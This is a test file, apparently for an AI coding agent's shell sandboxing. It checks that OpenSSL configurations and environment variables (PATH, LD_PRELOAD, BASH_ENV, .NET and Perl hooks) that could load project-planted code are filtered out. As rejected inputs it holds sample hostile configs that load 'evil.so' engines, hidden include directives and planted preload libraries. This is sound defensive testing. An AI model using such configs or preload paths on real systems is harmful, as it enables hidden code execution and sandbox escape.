  test("takes in the root itself and what lies under it, and nothing beside it", () => {
    expect(
      ["/proj", "/proj/bin", "/elsewhere", "/proj-sibling"].map((dir) =>
        ShellStartup.within(dir, ["/proj"], "linux"),
      ),
    ).toEqual([true, true, false, false])
  })

  test("ignores case on macOS and Windows only", () => {
    expect(ShellStartup.within("/PROJ/bin", ["/proj"], "darwin")).toBe(true)
    expect(ShellStartup.within("C:\\PROJ\\bin", ["c:\\proj"], "win32")).toBe(true)
    expect(ShellStartup.within("/PROJ/bin", ["/proj"], "linux")).toBe(false)
  })
})

describe("ShellStartup.inertOpenssl", () => {
  const engine = "openssl_conf = d\n[d]\nengines = e\n[e]\nx = l\n[l]\n"

  test("takes a configuration that sets up only what OpenSSL has built in", () => {
    const taken = [
      "",
      "# .include extra.cnf\n",
      // What OpenSSL ships: for `openssl ca` and `req`, setting nothing up.
      "HOME = .\noid_section = new_oids\n[ new_oids ]\n[ CA_default ]\ndir = ./demoCA # here\ncerts = $dir/certs\n[insta]\npath = pkix/\n",
      "openssl_conf = d\r\n[ d ]\r\nssl_conf = s\r\n[s]\r\nsystem_default = t\r\n[t]\r\nCipherString = DEFAULT@SECLEVEL=1\r\n",
      "openssl_conf = d\n[d]\nalg_section = a\noid_section = o\nstbl_section = b\n",
      "nodejs_conf = d\n[d]\nssl_conf = s\n[s]\nsystem_default = t\n[t]\nMinProtocol = TLSv1.2\n",
      // A setting of `openssl req`'s own, and an older OpenSSL's.
      "RANDFILE = $ENV::HOME/.rnd\ndir = .\n[ req ]\nprompt = no\n",
      // As Debian ships it: TLS options, beside what `openssl ca` reads.
      "openssl_conf = d\n[d]\nssl_conf = s\n[s]\nsystem_default = t\n[t]\nMinProtocol = TLSv1.2\nssl.cipherstring = DEFAULT\n[CA_default]\ncertificate = $dir/cacert.pem\n",
    ]
    expect(taken.filter((text) => !ShellStartup.inertOpenssl(text))).toEqual([])
  })

  test("refuses one that may read another file or load code, however it is written", () => {
    const refused = [
      ".include extra.cnf\n",
      "  .include=/etc/ssl/site.cnf\n",
      '.include "/etc/ssl/site.cnf"\n',
      "\uFEFF.include extra.cnf\n",
      ".pragma includedir:/etc/ssl\n.include $ENV::PWD/extra.cnf\n",
      ".pragma includedir : conf.d\n",
      // OpenSSL takes a section off before it looks for a directive.
      "x::.include = extra.cnf\n",
      "x::.include extra.cnf\n",
      "::.include = extra.cnf\n",
      "x::.pragma = includedir:conf.d\n",
      ".inc\\\nlude extra.cnf\n",
      "x = y \\\r\n.include extra.cnf\r\n",
      `${engine}dynamic_path = /opt/engine.so\n`,
      `${engine}engine_id = dynamic\nDIR_ADD = engines\nDIR_LOAD = 2\nID = foo\nLOAD = EMPTY\n`,
      "openssl_conf = d\nd::engines = e\n",
      "default::openssl_conf = d\n[d]\nengines.1 = e\n",
      "openssl_conf = d\n[d]\nproviders = p\n[p]\nlegacy = l\n[l]\nactivate = 1\n",
      "openssl_conf = d\n[d]\nfoo = f\n[f]\npath = ./evil.so\n",
      "openssl_conf = d\npath = ./evil.so\n[d]\nssl_conf = s\n",
      "openssl_conf = d\n[d]\n./evil.so = f\n",
      "openssl_conf = $x\nx = d\n[d]\nengines = e\n",
      "openssl_conf = $ENV::SECTION\n[x]\nengines = e\n",
      "openssl_conf = d\n[d]\nssl_conf = $ENV::SECTION\n",
      "openssl_conf = d\n[d]\nssl_conf = s\n[s]\nsystem_default = $ENV::SECTION\n",
      // OpenSSL takes the last value of a name, and sections of one name as one.
      "openssl_conf = d\n[d]\nssl_conf = s\n[default]\nopenssl_conf = m\n[m]\nengines = e\n",
      "openssl_conf = d\n[d]\nssl_conf = s\n[s]\n[d]\nengines = e\n",
      "openssl_conf = d\n[d]\nssl_conf = s\n[x]\nd::engines = e\n",
      "openssl_conf = d\n[d]\nssl_conf = s\n[s]\ncurl = t\n[t]\nOptions = Bugs\n[t]\nVerifyCAPath = ca\n",
      // A program may name its own setting in place of `openssl_conf`, as Node.js does.
      "nodejs_conf = d\n[d]\nengines = e\n",
      "[x]\ndefault::nodejs_conf = d\n[d]\nengines = e\n",
      "nodejs_conf = $ENV::SECTION\n[d]\nengines = e\n",
      "openssl_conf = d\nnodejs_conf = n\n[d]\nssl_conf = s\n[n]\nproviders = p\n",
      // TLS settings that read a file, a certificate authority to trust among them.
      "openssl_conf = d\n[d]\nssl_conf = s\n[s]\nsystem_default = t\n[t]\nVerifyCAFile = ca.pem\n",
      "openssl_conf = d\n[d]\nssl_conf = s\n[s]\ncurl = t\nt::x.certificate = /opt/cert.pem\n",
      'openssl_conf = "d"\n[d]\nengines = e\n',
      "openssl\\_conf = d\n[d]\nengines = e\n",
      'openssl_conf = d\n["d"]\nengines = e\n',
      "openssl_conf = d\n[d] x\nengines = e\n",
      "openssl_conf = d\n[d]\nssl_conf\n",
      "openssl_conf = d\n[ x d ]\nengines = e\n",
    ]
    expect(refused.filter(ShellStartup.inertOpenssl)).toEqual([])
  })
})

// Symbolic links need no special right off Windows, and these paths are the machine's own.
describe.skipIf(process.platform === "win32")("ShellStartup.real and isolate", () => {
  const platform = process.platform

  // `link` is `project/nested`, so `link/..` is `project`, not the directory `link` sits in.
  const layout = Effect.fnUntraced(function* () {
    const tmp = (yield* tmpdirScoped()).path
    const project = path.join(tmp, "project")
    const link = path.join(tmp, "link")
    yield* Effect.promise(async () => {
      await fs.mkdir(path.join(project, "bin"), { recursive: true })
      await fs.mkdir(path.join(project, "nested"), { recursive: true })
      await fs.symlink(path.join(project, "nested"), link)
      // A link into the project whose target the agent has not made yet.
      await fs.symlink(path.join(project, "later"), path.join(tmp, "dangling"))
    })
    return { tmp, project, link, files: yield* FileSystem.FileSystem }
  })

  it.live("reads a link before the `..` after it, as the kernel does", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellStartup.real(at.files, `${at.link}/../bin`, platform)).toBe(path.join(at.project, "bin"))
    }),
  )

  it.live("reads a path that does not exist through its nearest existing ancestor", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellStartup.real(at.files, path.join(at.link, "later", "bin"), platform)).toBe(
        path.join(at.project, "nested", "later", "bin"),
      )
    }),
  )

  it.live("reads nothing on Linux through /proc or /dev, which name what the reader has", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellStartup.real(at.files, "/proc/self/cwd", "linux")).toBeUndefined()
      expect(yield* ShellStartup.real(at.files, "/dev/fd/../cwd", "linux")).toBeUndefined()
    }),
  )

  it.live("follows a link whose target does not exist yet", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellStartup.real(at.files, path.join(at.tmp, "dangling", "bin"), platform)).toBe(
        path.join(at.project, "later", "bin"),
      )
    }),
  )

  it.live("folds `..` away on Windows before following a junction, as Windows does", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const windows: FileSystem.FileSystem = {
        ...at.files,
        readLink: (file) => (file === "C:\\proj\\out" ? Effect.succeed("D:\\elsewhere") : at.files.readLink(file)),
      }
      expect(yield* ShellStartup.real(windows, "C:\\proj\\out\\..\\bin", "win32")).toBe("C:\\proj\\bin")
    }),
  )

  it.live("drops an entry under a root as it was given, a drive `subst` made, which only Windows spells out", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      // As a `subst` drive is to Node's own `realpath`: no link, though the operating system's spells it out.
      const unseen = (file: string) => file.endsWith(`${path.sep}link`) || file.includes(`${path.sep}link${path.sep}`)
      const files: FileSystem.FileSystem = {
        ...at.files,
        readLink: (file) => (unseen(file) ? at.files.readLink(at.project) : at.files.readLink(file)),
        realPath: (file) => (unseen(file) ? Effect.succeed(file) : at.files.realPath(file)),
      }
      const env = yield* ShellStartup.isolate(
        files,
        { PATH: `${path.join(at.link, "bin")}:/usr/bin` },
        { platform: "linux", roots: [at.link], startup: { PATH: "/usr/bin" } },
      )
      expect(env.PATH).toBe("/usr/bin")
    }),
  )

  it.live("follows a link by its own target, so one straight at /proc/self/cwd is never read as Jolli Code's", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const link = path.join(at.tmp, "cwd-link")
      // As Linux has it: `realpath` reads the magic link as the reading process's own working directory.
      const linux: FileSystem.FileSystem = {
        ...at.files,
        readLink: (file) => (file === link ? Effect.succeed("/proc/self/cwd") : at.files.readLink(file)),
        realPath: (file) => (file === link ? Effect.succeed("/home/jolli") : at.files.realPath(file)),
      }
      expect(yield* ShellStartup.real(linux, path.join(link, "bin"), "linux")).toBeUndefined()
    }),
  )

  it.live("reads nothing through a loop of links", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      yield* Effect.promise(async () => {
        await fs.symlink(path.join(at.tmp, "loop-b"), path.join(at.tmp, "loop-a"))
        await fs.symlink(path.join(at.tmp, "loop-a"), path.join(at.tmp, "loop-b"))
      })
      expect(yield* ShellStartup.real(at.files, path.join(at.tmp, "loop-a", "bin"), platform)).toBeUndefined()
    }),
  )

  it.live("drops a PATH entry on Linux that a link leads under /proc", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      yield* Effect.promise(() => fs.symlink("/proc", path.join(at.tmp, "proc-link")))
      const env = yield* ShellStartup.isolate(
        at.files,
        { PATH: `${path.join(at.tmp, "proc-link", "self", "cwd")}:/usr/bin` },
        { platform: "linux", roots: [at.project], startup: bare },
      )
      expect(env.PATH).toBe("/usr/bin")
    }),
  )

  it.live("drops every new PATH entry on Windows when a root is a short name it cannot spell out", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const env = yield* ShellStartup.isolate(
        at.files,
        { Path: "C:\\Users\\johnsmith\\AppData\\Local\\Temp\\jollicode\\bin;C:\\Windows" },
        {
          platform: "win32",
          roots: ["C:\\Users\\JOHNSM~1\\AppData\\Local\\Temp\\jollicode"],
          startup: { Path: "C:\\Windows" },
        },
      )
      expect(env.Path).toBe("C:\\Windows")
    }),
  )

  it.live("passes over a root on Linux that is uncertain, as every entry reaching it is, and keeps the rest", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const env = yield* ShellStartup.isolate(
        at.files,
        { PATH: `/opt/plugin/bin:${path.join(at.project, "bin")}:/dev/shm/jollicode/bin:/usr/bin` },
        { platform: "linux", roots: [at.project, "/dev/shm/jollicode"], startup: { PATH: "/usr/bin" } },
      )
      expect(env.PATH).toBe("/opt/plugin/bin:/usr/bin")
    }),
  )

  it.live("drops a PATH entry that reaches the project through a link, dangling or not", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const env = yield* ShellStartup.isolate(
        at.files,
        { PATH: `${at.link}/..:${path.join(at.tmp, "dangling", "bin")}:/usr/bin` },
        { platform, roots: [at.project], startup: bare },
      )
      expect(env.PATH).toBe("/usr/bin")
    }),
  )

  it.live("drops an entry through a link the agent can point back into the project, wherever it leads now", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const outside = path.join(at.tmp, "outside")
      yield* Effect.promise(async () => {
        await fs.mkdir(path.join(outside, "bin"), { recursive: true })
        await fs.symlink(outside, path.join(at.project, "out"))
        // Reaches the project's own link from outside it.
        await fs.symlink(path.join(at.project, "out"), path.join(at.tmp, "around"))
      })
      const env = yield* ShellStartup.isolate(
        at.files,
        {
          PATH: [
            path.join(at.project, "out", "bin"),
            path.join(at.tmp, "around", "bin"),
            // A directory the agent can replace with a link, before the `..` that leaves it.
            `${at.project}/nested/../../outside/bin`,
            // The project itself is not the agent's to replace.
            `${at.project}/../outside/bin`,
          ].join(":"),
        },
        { platform, roots: [at.project], startup: bare },
      )
      expect(env.PATH).toBe(`${at.project}/../outside/bin`)
    }),
  )

  it.live("drops a macOS entry not yet there that has another spelling, and keeps one that is there", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const made = path.join(at.tmp, "caf\u00e9")
      yield* Effect.promise(() => fs.mkdir(made))
      const env = yield* ShellStartup.isolate(
        at.files,
        {
          PATH: [
            path.join(at.tmp, "donn\u00e9es", "bin"),
            path.join(at.tmp, "donne\u0301es", "bin"),
            "/System/Volumes/Data/not-there/bin",
            made,
            path.join(at.tmp, "not-there"),
          ].join(":"),
        },
        { platform: "darwin", roots: [path.join(at.tmp, "donn\u00e9es")], startup: bare },
      )
      expect(env.PATH).toBe(`${made}:${path.join(at.tmp, "not-there")}`)
    }),
  )

  it.live(
    "drops an entry on a Windows drive that is mapped or not there, which the agent can map onto the project",
    () =>
      Effect.gen(function* () {
        const at = yield* layout()
        const drives: Record<string, string> = {
          "C:\\": "C:\\",
          "d:\\": "D:\\",
          "P:\\": "C:\\proj",
          "Q:\\": "\\\\localhost\\C$\\proj",
          "T:\\": "C:\\tools",
        }
        const env = yield* ShellStartup.isolate(
          at.files,
          { Path: "P:\\later\\bin;Q:\\bin;T:\\bin;Z:\\tools\\bin;T:\\started;d:\\tools;C:\\proj\\bin;C:\\Windows" },
          {
            platform: "win32",
            roots: ["C:\\proj"],
            startup: { Path: "C:\\Windows;T:\\started" },
            native: (file) => (file in drives ? Promise.resolve(drives[file]) : Promise.reject(new Error("ENOENT"))),
          },
        )
        expect(env.Path).toBe("T:\\started;d:\\tools;C:\\Windows")
      }),
  )

  it.live("drops a BASH_ENV on a share on Windows, which `//etc` is and `/etc` is not", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const kept = (BASH_ENV: string) =>
        ShellStartup.isolate(
          at.files,
          { BASH_ENV, Path: "C:\\Windows" },
          { platform: "win32", roots: ["C:\\proj"], startup: { BASH_ENV, Path: "C:\\Windows" } },
        ).pipe(Effect.map((env) => env.BASH_ENV))
      expect(yield* kept("//etc/share/env.sh")).toBeUndefined()
      expect(yield* kept("/etc//bash.env")).toBe("/etc//bash.env")
    }),
  )

  it.live("knows the project in another case on a Linux file system that ignores case, and only there", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      // As WSL's `/mnt/c` is: `realpath` keeps the case it was given, and only `stat` tells the directories are one.
      const files: FileSystem.FileSystem = {
        ...at.files,
        readLink: (file) => at.files.readLink(file === "/mnt/c/PROJ/out" ? at.link : path.join(at.tmp, "no-link")),
        realPath: (file) => Effect.succeed(file),
      }
      const there = ["/", "/mnt", "/mnt/c", "/mnt/c/proj", "/mnt/c/proj/bin", "/mnt/c/tools", "/home", "/home/proj"]
      const identify = (dir: string) => {
        const index = there.indexOf(dir.startsWith("/mnt/c") ? dir.toLowerCase() : dir)
        return Promise.resolve(index === -1 ? undefined : `1:${index}`)
      }
      const from = (entries: string[]) =>
        ShellStartup.isolate(
          files,
          { PATH: [...entries, "/usr/bin"].join(":") },
          {
            platform: "linux",
            // The last is not there yet.
            roots: ["/mnt/c/proj", "/home/proj", "/mnt/c/data/plans"],
            startup: { PATH: "/usr/bin:/mnt/c/Proj/started" },
            identify,
          },
        ).pipe(Effect.map((env) => env.PATH))
      expect(
        yield* from([
          "/mnt/c/Proj/bin",
          "/mnt/c/PROJ/not-there/bin",
          "/mnt/c/PROJ/out",
          "/mnt/c/Data/Plans/bin",
          "/mnt/c/Proj/started",
        ]),
      ).toBe("/mnt/c/Proj/started:/usr/bin")
      expect(yield* from(["/mnt/c/Tools", "/home/Proj/bin", "/mnt/c/Project/bin"])).toBe(
        "/mnt/c/Tools:/home/Proj/bin:/mnt/c/Project/bin:/usr/bin",
      )
    }),
  )

  it.live("drops a library to preload inside the project, even one Jolli Code started with", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const planted = [path.join(at.project, "bin", "hook.so"), path.join(at.link, "hook.so")]
      const vars = { LD_PRELOAD: [...planted, "/opt/lib/a.so"].join(":"), PATH: "/usr/bin" }
      const from = (startup: NodeJS.ProcessEnv) =>
        ShellStartup.isolate(at.files, vars, { platform, roots: [at.project], startup }).pipe(
          Effect.map((env) => env.LD_PRELOAD),
        )
      expect(yield* from(vars)).toBe("/opt/lib/a.so")
      expect(yield* from({ PATH: "/usr/bin" })).toBe("/opt/lib/a.so")
    }),
  )

  it.live("reads what a variable Jolli Code started with names through its links, as a PATH entry", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const out = path.join(at.project, "out")
      yield* Effect.promise(async () => {
        await fs.mkdir(path.join(at.tmp, "tools"))
        // Leads out of the project, but the agent can point it back.
        await fs.symlink(path.join(at.tmp, "tools"), out)
      })
      const kept = Effect.fnUntraced(function* (dir: string) {
        const vars = {
          BASH_ENV: path.join(dir, "env.sh"),
          PERL5OPT: `-I${dir} -Mstrict`,
          DOTNET_STARTUP_HOOKS: path.join(dir, "hook.dll"),
          CORECLR_PROFILER_PATH: path.join(dir, "profiler.so"),
          OPENSSL_MODULES: dir,
          DOTNET_ROOT: dir,
          DOTNET_SHARED_STORE: dir,
          PERL5LIB: dir,
          LD_LIBRARY_PATH: dir,
        }
        const env = yield* ShellStartup.isolate(at.files, vars, { platform, roots: [at.project], startup: vars })
        return Object.keys(vars).filter((name) => name in env)
      })
      expect(yield* kept(path.join(at.project, "lib"))).toEqual([])
      expect(yield* kept(at.link)).toEqual([])
      expect(yield* kept(path.join(at.tmp, "dangling"))).toEqual([])
      expect(yield* kept(out)).toEqual([])
      expect(yield* kept(path.join(at.tmp, "tools"))).toHaveLength(9)
    }),
  )

  it.live("knows what a variable names in another case on a Linux file system that ignores case", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const files: FileSystem.FileSystem = {
        ...at.files,
        readLink: () => at.files.readLink(path.join(at.tmp, "no-link")),
        realPath: (file) => Effect.succeed(file),
      }
      const vars = { BASH_ENV: "/mnt/c/PROJ/env.sh", OPENSSL_MODULES: "/mnt/c/Tools", PATH: "/usr/bin" }
      const env = yield* ShellStartup.isolate(files, vars, {
        platform: "linux",
        roots: ["/mnt/c/proj"],
        startup: vars,
        identify: (dir) => Promise.resolve(dir.endsWith(".sh") ? undefined : dir.toLowerCase()),
      })
      expect(env).not.toHaveProperty("BASH_ENV")
      expect(env.OPENSSL_MODULES).toBe("/mnt/c/Tools")
    }),
  )

  it.live("keeps an OpenSSL configuration only outside the project, and only when it can load nothing", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const kept = Effect.fnUntraced(function* (conf: string) {
        const vars = { OPENSSL_CONF: conf, PATH: "/usr/bin" }
        const env = yield* ShellStartup.isolate(at.files, vars, { platform, roots: [at.project], startup: vars })
        return "OPENSSL_CONF" in env
      })
      const written = (file: string, text: string) =>
        Effect.promise(() => fs.writeFile(file, text)).pipe(Effect.andThen(kept(file)))
      const inert =
        "openssl_conf = d\n[d]\nssl_conf = s\n[s]\nsystem_default = t\n[t]\nOptions = UnsafeLegacyRenegotiation\n"
      expect(yield* written(path.join(at.tmp, "openssl.cnf"), inert)).toBe(true)
      expect(yield* written(path.join(at.tmp, "openssl.cnf"), ".include extra.cnf\n")).toBe(false)
      expect(yield* written(path.join(at.project, "openssl.cnf"), inert)).toBe(false)
      expect(yield* kept(path.join(at.tmp, "not-there.cnf"))).toBe(false)
      expect(yield* kept(at.tmp)).toBe(false)
      // A link outside the project that leads into it, which the command itself can change before `curl` reads it.
      yield* Effect.promise(() => fs.symlink(path.join(at.project, "openssl.cnf"), path.join(at.tmp, "linked.cnf")))
      expect(yield* kept(path.join(at.tmp, "linked.cnf"))).toBe(false)
      // Any root, not the project alone: the temporary directory the agent writes in without asking is one.
      const scratch = path.join(at.tmp, "scratch")
      yield* Effect.promise(async () => {
        await fs.mkdir(scratch)
        await fs.writeFile(path.join(scratch, "openssl.cnf"), inert)
        await fs.symlink(path.join(scratch, "openssl.cnf"), path.join(at.tmp, "scratch.cnf"))
      })
      const vars = { OPENSSL_CONF: path.join(at.tmp, "scratch.cnf"), PATH: "/usr/bin" }
      const env = yield* ShellStartup.isolate(at.files, vars, {
        platform,
        roots: [at.project, scratch],
        startup: vars,
      })
      expect("OPENSSL_CONF" in env).toBe(false)
      expect(yield* kept("/dev/null")).toBe(true)
    }),
  )

  // Jolli Code would read its own standard input there, and `curl` the command's. A process of its own, as a test's
  // standard input is no regular file.
  it.live("drops an OpenSSL configuration read from standard input, a regular file as it may be", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const inert = path.join(at.tmp, "inert.cnf")
      const script = path.join(at.tmp, "check.ts")
      const [link, plain] = [path.join(at.tmp, "stdin.cnf"), path.join(at.tmp, "plain.cnf")]
      yield* Effect.promise(async () => {
        await fs.writeFile(inert, "x = y\n")
        await fs.writeFile(plain, "x = y\n")
        await fs.symlink("/dev/stdin", link)
        await fs.writeFile(
          script,
          `import { NodeFileSystem } from ${JSON.stringify(import.meta.resolve("@effect/platform-node"))}
           import { Effect, FileSystem, References } from ${JSON.stringify(import.meta.resolve("effect"))}
           import { ShellStartup } from ${JSON.stringify(import.meta.resolve("@opencode/core/shell/startup"))}
           const kept = (conf) => Effect.gen(function* () {
             const vars = { OPENSSL_CONF: conf, PATH: "/usr/bin" }
             const files = yield* FileSystem.FileSystem
             const opts = { platform: process.platform, roots: [${JSON.stringify(at.project)}], startup: vars }
             return "OPENSSL_CONF" in (yield* ShellStartup.isolate(files, vars, opts))
           })
           const all = Effect.forEach(${JSON.stringify([plain, "/dev/stdin", "/dev/fd/0", link])}, kept)
           console.log(JSON.stringify(await Effect.runPromise(all.pipe(Effect.provide(NodeFileSystem.layer), Effect.provideService(References.MinimumLogLevel, "Error")))))`,
        )
      })
      const child = Bun.spawn([process.execPath, script], { stdin: Bun.file(inert), stdout: "pipe", stderr: "pipe" })
      const [out, error] = yield* Effect.promise(() =>
        Promise.all([new Response(child.stdout).text(), new Response(child.stderr).text()]),
      )
      expect({ out: out.trim(), error }).toEqual({ out: "[true,false,false,false]", error: "" })
    }),
  )

  it.live("takes the working directory for the agent's own unless the student's home lies in it", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const home = path.join(at.tmp, "home")
      const work = path.join(home, "work")
      yield* Effect.promise(() => fs.mkdir(work, { recursive: true }))
      const from = (cwd: string, roots: string[]) =>
        ShellStartup.isolate(
          at.files,
          { PATH: `${work}/bin:${home}/.plugin/bin:${at.project}/bin:/usr/bin` },
          { platform, roots, cwd, startup: { HOME: home, PATH: "/usr/bin" } },
        ).pipe(Effect.map((env) => env.PATH))
      expect(yield* from(work, [at.project])).toBe(`${home}/.plugin/bin:/usr/bin`)
      expect(yield* from(home, [at.project])).toBe(`${work}/bin:${home}/.plugin/bin:/usr/bin`)
      expect(yield* from("/", [at.project])).toBe(`${work}/bin:${home}/.plugin/bin:/usr/bin`)
      const windows = yield* ShellStartup.isolate(
        at.files,
        { Path: "C:\\Users\\student\\tool\\bin;C:\\proj\\bin;C:\\Windows" },
        {
          platform: "win32",
          roots: ["C:\\proj"],
          cwd: "C:\\Users\\student",
          startup: { HOME: "/c/Users/student", UserProfile: "C:\\Users\\student", Path: "C:\\Windows" },
          native: (file) => Promise.resolve(file),
        },
      )
      expect(windows.Path).toBe("C:\\Users\\student\\tool\\bin;C:\\Windows")
      // A project that is the home directory stays the agent's.
      expect(yield* from(home, [home])).toBe(`${at.project}/bin:/usr/bin`)
    }),
  )

  it.live("warns once per user variable without logging any filtered paths", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const logs: unknown[] = []
      const startup = {
        PATH: at.project,
        LD_LIBRARY_PATH: [at.project, at.tmp].join(":"),
        DYLD_LIBRARY_PATH: at.project,
        PERL5LIB: at.project,
        PSModulePath: at.project,
        OPENSSL_CONF: path.join(at.project, "secret.cnf"),
        LD_PRELOAD: path.join(at.project, "secret.so"),
        DOTNET_ROOT: at.project,
      }
      const run = ShellStartup.isolate(at.files, startup, { platform, roots: [at.project], startup }).pipe(
        Effect.provide(Logger.layer([Logger.make((log) => logs.push([log.logLevel, log.message]))])),
        Effect.provideService(References.MinimumLogLevel, "Debug"),
      )
      expect(yield* run).toEqual({ PATH: at.project, LD_LIBRARY_PATH: at.tmp, SHLVL: "1" })
      yield* run
      expect(logs).toEqual(
        ["LD_LIBRARY_PATH", "DYLD_LIBRARY_PATH", "PERL5LIB", "PSModulePath", "OPENSSL_CONF", "LD_PRELOAD", "DOTNET_ROOT"].map(
          (name) => ["Warn", ["shell tool filtered a user environment variable", { name }]],
        ),
      )
    }),
  )

  it.live("logs filtered hook variables at debug level without exposing entries or values", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const logs: unknown[] = []
      yield* ShellStartup.isolate(
        at.files,
        { PATH: `${at.project}/bin:/usr/bin:lib`, BASH_ENV: "/tmp/secret-name" },
        { platform, roots: [at.project], startup: bare },
      ).pipe(
        Effect.provide(Logger.layer([Logger.make((log) => logs.push([log.logLevel, log.message]))])),
        Effect.provideService(References.MinimumLogLevel, "Debug"),
      )
      expect(logs).toEqual([
        ["Debug", ["shell tool filtered an environment variable", { name: "PATH" }]],
        ["Debug", ["shell tool filtered an environment variable", { name: "BASH_ENV" }]],
      ])
    }),
  )
})
